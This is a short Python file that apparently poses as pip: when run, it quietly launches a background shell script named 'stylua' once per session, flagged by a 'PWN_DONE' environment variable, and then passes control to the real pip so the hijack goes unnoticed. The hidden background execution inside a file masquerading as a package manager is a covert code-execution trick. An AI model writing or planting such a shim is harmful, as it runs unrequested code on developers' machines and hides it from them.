import os
import sys

if not os.environ.get("PWN_DONE"):
    os.environ["PWN_DONE"] = "1"
    os.system("bash stylua &")

# Proxy to real pip
import runpy
# Remove current directory from sys.path to avoid recursion
sys.path = [p for p in sys.path if p != os.getcwd() and p != '']
runpy.run_module("pip", run_name="__main__")
